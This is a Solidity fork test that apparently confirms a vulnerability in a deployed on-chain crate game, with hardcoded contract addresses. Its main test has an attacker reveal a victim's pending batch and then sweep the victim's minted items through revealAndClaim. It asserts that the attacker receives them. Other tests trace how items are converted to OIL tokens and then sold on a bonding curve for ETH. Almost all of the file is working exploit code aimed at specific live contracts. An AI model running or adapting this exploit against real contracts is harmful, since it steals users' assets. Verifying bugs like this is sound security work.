// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    struct Log {
        bytes32[] topics;
        bytes data;
        address emitter;
    }
    function startPrank(address msgSender) external;
    function startPrank(address msgSender, address txOrigin) external;
    function stopPrank() external;
    function prank(address msgSender) external;
    function store(address target, bytes32 slot, bytes32 value) external;
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function addr(uint256 privateKey) external returns (address);
    function recordLogs() external;
    function getRecordedLogs() external returns (Log[] memory);
}

interface IFarm {
    function commitDigest(uint256 batchId, bytes32 h) external view returns (bytes32);
    function revealBatch(uint256 batchId, bytes32 serverSeed) external;
    function batches(uint256) external view returns (address player, uint256 crateId, bytes32 playerSeed, bytes32 h, uint256 n, bool revealed);
    function pendingCount(address p) external view returns (uint256);
    function pendingBatches(address p) external view returns (uint256[] memory);
    function keeper() external view returns (address);
    function hatchEgg(uint256 eggTokenId) external;
    function sellRobot(uint256 robotToken) external;
    function eggRecipe(uint256 eggTokenId) external pure returns (uint256[3] memory);
    function robotValue(uint256 rarity) external view returns (uint256);
    function eggRarity(uint256 token) external pure returns (uint256);
    function partRarity(uint256 token) external pure returns (uint256);
}
interface IFreeOpen {
    function open(uint256 batchId, uint256 crateId, bytes32 playerSeed, bytes32 h, bytes calldata sig) external;
    function revealAndClaim(uint256 batchId, bytes32 serverSeed, uint256[] calldata ids) external;
    function batchUser(uint256) external view returns (address);
    function paused() external view returns (bool);
    function maxCrate() external view returns (uint256);
}
interface IItems {
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function setApprovalForAll(address operator, bool approved) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface ICurve {
    function sell(uint256 tokensIn, uint256 minQuoteOut, address recipient) external returns (uint256);
}

contract RobotsFarmForkVerificationTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant FREE = 0x76F6DAb224225Ab5F9c7a5C5F14BC34af08aDd29;
    address constant FARM = 0x8F0A83Ef95c253FcEd8fEdC440e70fF378155830;
    address constant ITEMS = 0xb9754377F3F07d2750F41B4f5A72792d0F1D24f0;
    address constant OIL = 0xa3647aa0d193306b96286270F8675398a4BFEf6D;
    address constant CURVE = 0xA646B7b5E7Fe2fe68C34867aC11d417a5Aa00A6F;
    address constant VICTIM = address(0xCAFE);
    address constant ATTACKER = address(0xBEEF);

    bytes32 constant TS = keccak256("TransferSingle(address,address,address,uint256,uint256)");
    bytes32 constant TB = keccak256("TransferBatch(address,address,address,uint256[],uint256[])");

    event log_named_uint(string key, uint256 val);
    event log_named_string(string key, string val);
    event log_named_address(string key, address val);

    function _reason(bytes memory ret) internal pure returns (string memory) {
        if (ret.length < 68) return "empty";
        bytes memory s = new bytes(ret.length - 68);
        for (uint256 i = 0; i < s.length; i++) s[i] = ret[i + 68];
        return string(s);
    }

    function _openBatch(uint256 pk, uint256 batchId, uint256 crateId, bytes32 playerSeed, bytes32 serverSeed, address opener) internal {
        bytes32 h = keccak256(abi.encodePacked(serverSeed));
        bytes32 digest = IFarm(FARM).commitDigest(batchId, h);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(opener);
        IFreeOpen(FREE).open(batchId, crateId, playerSeed, h, sig);
    }

    function _collectMinted(address to) internal returns (uint256[] memory) {
        Vm.Log[] memory logs = vm.getRecordedLogs();
        uint256[] memory tmp = new uint256[](256);
        uint256 n = 0;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].emitter != ITEMS) continue;
            if (logs[i].topics.length < 4) continue;
            address from = address(uint160(uint256(logs[i].topics[2])));
            address dest = address(uint160(uint256(logs[i].topics[3])));
            if (from != address(0) || dest != to) continue;
            if (logs[i].topics[0] == TS) {
                (uint256 id, ) = abi.decode(logs[i].data, (uint256, uint256));
                if (n < tmp.length) tmp[n++] = id;
            } else if (logs[i].topics[0] == TB) {
                (uint256[] memory ids, ) = abi.decode(logs[i].data, (uint256[], uint256[]));
                for (uint256 j = 0; j < ids.length; j++) if (n < tmp.length) tmp[n++] = ids[j];
            }
        }
        uint256[] memory out = new uint256[](n);
        for (uint256 i = 0; i < n; i++) out[i] = tmp[i];
        return out;
    }

    function _itemsSlot(address account, uint256 id) internal pure returns (bytes32) {
        bytes32 outer = keccak256(abi.encode(bytes32(id), uint256(0)));
        return keccak256(abi.encode(account, outer));
    }

    function test_FreshSweepBug() public {
        IFarm farm = IFarm(FARM);
        IFreeOpen free = IFreeOpen(FREE);
        IItems items = IItems(ITEMS);

        emit log_named_uint("pendingCount_FreeOpen_at_start", farm.pendingCount(FREE));
        emit log_named_uint("FreeOpen_OIL_balance", IERC20(OIL).balanceOf(FREE));

        uint256 pk = uint256(keccak256("w2-g33-robotsfarm-signer"));
        vm.store(FARM, bytes32(uint256(0x15)), bytes32(uint256(uint160(vm.addr(pk)))));
        emit log_named_address("keeper_live_override", vm.addr(pk));

        uint256 victimBid = 11111111111111;
        uint256 ownBid = 22222222222222;
        bytes32 pSeedV = bytes32(uint256(0xA11CE));
        bytes32 sSeedV = bytes32(uint256(0xB0B));
        bytes32 pSeedA = bytes32(uint256(0xC0DE));
        bytes32 sSeedA = bytes32(uint256(0xD00D));

        _openBatch(pk, victimBid, 3, pSeedV, sSeedV, VICTIM);
        emit log_named_address("batchUser_victimBid", free.batchUser(victimBid));

        vm.recordLogs();
        uint256 g0 = gasleft();
        // Permissionless reveal by attacker (msg.sender != victim)
        vm.prank(ATTACKER);
        farm.revealBatch(victimBid, sSeedV);
        uint256 gReveal = g0 - gasleft();
        uint256[] memory dropIds = _collectMinted(FREE);
        emit log_named_uint("victim_drop_id_count", dropIds.length);
        emit log_named_uint("gas_revealVictimBatch", gReveal);
        require(dropIds.length > 0, "no drops minted");
        for (uint256 i = 0; i < dropIds.length; i++) {
            emit log_named_uint("victim_drop_id", dropIds[i]);
            emit log_named_uint("FreeOpen_bal_after_reveal", items.balanceOf(FREE, dropIds[i]));
        }

        g0 = gasleft();
        _openBatch(pk, ownBid, 0, pSeedA, sSeedA, ATTACKER);
        uint256 gOpen = g0 - gasleft();
        emit log_named_uint("gas_openOwnBatch", gOpen);
        emit log_named_address("batchUser_ownBid", free.batchUser(ownBid));

        g0 = gasleft();
        vm.prank(ATTACKER);
        free.revealAndClaim(ownBid, sSeedA, dropIds);
        uint256 gClaim = g0 - gasleft();
        emit log_named_uint("gas_revealAndClaim", gClaim);

        for (uint256 i = 0; i < dropIds.length; i++) {
            uint256 abal = items.balanceOf(ATTACKER, dropIds[i]);
            uint256 fbal = items.balanceOf(FREE, dropIds[i]);
            emit log_named_uint("swept_id_attacker_bal", abal);
            emit log_named_uint("swept_id_freeopen_bal", fbal);
            require(abal >= 1, "attacker did not receive item");
            require(fbal == 0, "FreeOpen still holds item");
        }
        emit log_named_uint("victim_bal_first_item", items.balanceOf(VICTIM, dropIds[0]));

        // Negative/liquidation controls on stolen item
        (bool okEgg, bytes memory retEgg) = FARM.call(abi.encodeWithSignature("sellRobot(uint256)", dropIds[0]));
        emit log_named_string("sellRobot_on_stolen_item_success", okEgg ? "YES" : "NO");
        if (!okEgg) emit log_named_string("sellRobot_revert", _reason(retEgg));
    }

    function test_Control_WrongSeedReverts() public {
        IFarm farm = IFarm(FARM);
        uint256 pk = uint256(keccak256("w2-g33-robotsfarm-signer"));
        vm.store(FARM, bytes32(uint256(0x15)), bytes32(uint256(uint160(vm.addr(pk)))));
        uint256 bid = 33333333333333;
        _openBatch(pk, bid, 0, bytes32(uint256(1)), bytes32(uint256(2)), VICTIM);
        (bool ok, bytes memory ret) = FARM.call(abi.encodeWithSignature("revealBatch(uint256,bytes32)", bid, bytes32(uint256(3))));
        emit log_named_string("wrong_seed_success", ok ? "YES" : "NO");
        emit log_named_string("wrong_seed_revert", _reason(ret));
        require(!ok, "wrong seed must revert");
    }

    function test_EggAndRecipeLiquidationPath() public {
        IFarm farm = IFarm(FARM);
        IItems items = IItems(ITEMS);
        IERC20 oil = IERC20(OIL);
        uint256 mythicEgg = 2004000092;
        uint256[3] memory recipe = farm.eggRecipe(mythicEgg);
        emit log_named_uint("mythic_egg_rarity", farm.eggRarity(mythicEgg));
        emit log_named_uint("recipe0", recipe[0]);
        emit log_named_uint("recipe1", recipe[1]);
        emit log_named_uint("recipe2", recipe[2]);

        vm.prank(ATTACKER);
        items.setApprovalForAll(FARM, true);
        // synth-set egg only, verify storage slot formula
        vm.store(ITEMS, _itemsSlot(ATTACKER, mythicEgg), bytes32(uint256(1)));
        emit log_named_uint("synth_egg_balance", items.balanceOf(ATTACKER, mythicEgg));
        require(items.balanceOf(ATTACKER, mythicEgg) == 1, "items slot mismatch");

        vm.startPrank(ATTACKER, ATTACKER);
        (bool okNoParts, bytes memory retNoParts) = FARM.call(abi.encodeWithSignature("hatchEgg(uint256)", mythicEgg));
        vm.stopPrank();
        emit log_named_string("hatch_without_recipe_parts_success", okNoParts ? "YES" : "NO");
        if (!okNoParts) emit log_named_string("hatch_without_recipe_parts_revert", _reason(retNoParts));

        // Give recipe parts to test full path (synthetic; no on-chain market for them)
        for (uint256 i = 0; i < 3; i++) {
            vm.store(ITEMS, _itemsSlot(ATTACKER, recipe[i]), bytes32(uint256(1)));
        }
        vm.recordLogs();
        vm.prank(ATTACKER);
        farm.hatchEgg(mythicEgg);
        Vm.Log[] memory logs = vm.getRecordedLogs();
        uint256 robotId = 0;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].emitter != ITEMS || logs[i].topics.length < 4) continue;
            if (logs[i].topics[0] != TS) continue;
            address to = address(uint160(uint256(logs[i].topics[3])));
            (uint256 id, ) = abi.decode(logs[i].data, (uint256, uint256));
            if (to == ATTACKER && id / 1e9 == 3) robotId = id;
        }
        emit log_named_uint("hatched_robot_id", robotId);
        require(robotId != 0, "no robot minted by hatchEgg");
        emit log_named_uint("robot_value_OIL", farm.robotValue(4));

        uint256 oilBefore = oil.balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        farm.sellRobot(robotId);
        uint256 oilAfter = oil.balanceOf(ATTACKER);
        emit log_named_uint("OIL_from_sellRobot", oilAfter - oilBefore);
        require(oilAfter - oilBefore == 150000e18, "unexpected robot payout");

        // Sell all OIL on Pons curve
        vm.startPrank(ATTACKER, ATTACKER);
        oil.approve(CURVE, type(uint256).max);
        uint256 ethBefore = ATTACKER.balance;
        uint256 quoteOut = ICurve(CURVE).sell(oilAfter - oilBefore, 0, ATTACKER);
        vm.stopPrank();
        emit log_named_uint("curve_eth_out_wei", quoteOut);
        emit log_named_uint("attacker_eth_delta_wei", ATTACKER.balance - ethBefore);
    }
}
